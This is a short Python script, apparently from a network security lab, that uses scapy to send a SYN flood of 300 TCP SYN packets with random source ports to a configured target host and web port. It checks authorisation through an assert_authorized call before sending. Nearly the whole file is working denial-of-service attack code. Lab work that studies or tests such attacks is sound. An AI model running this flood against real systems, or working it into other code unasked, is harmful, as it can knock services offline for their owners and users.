"""Attaque 2 — Denial of Service SYN Flood (laboratoire)."""
import time
from scapy.all import IP, TCP, send, RandShort
from config import TARGET, WEB_PORT, assert_authorized


def syn_flood(target, port, nb_paquets=300, pause=0.01):
    assert_authorized(target)
    print(f"[flood] Envoi de {nb_paquets} paquets SYN vers {target}:{port}...")

    for i in range(nb_paquets):
        send(
            IP(dst=target) / TCP(dport=port, sport=RandShort(), flags="S"),
            verbose=0
        )

        if (i + 1) % 50 == 0:
            print(f"  ... {i + 1} paquets envoyes")

        time.sleep(pause)

    print(f"[flood] Termine. {nb_paquets} paquets SYN envoyes.")


if __name__ == "__main__":
    syn_flood(TARGET, WEB_PORT)
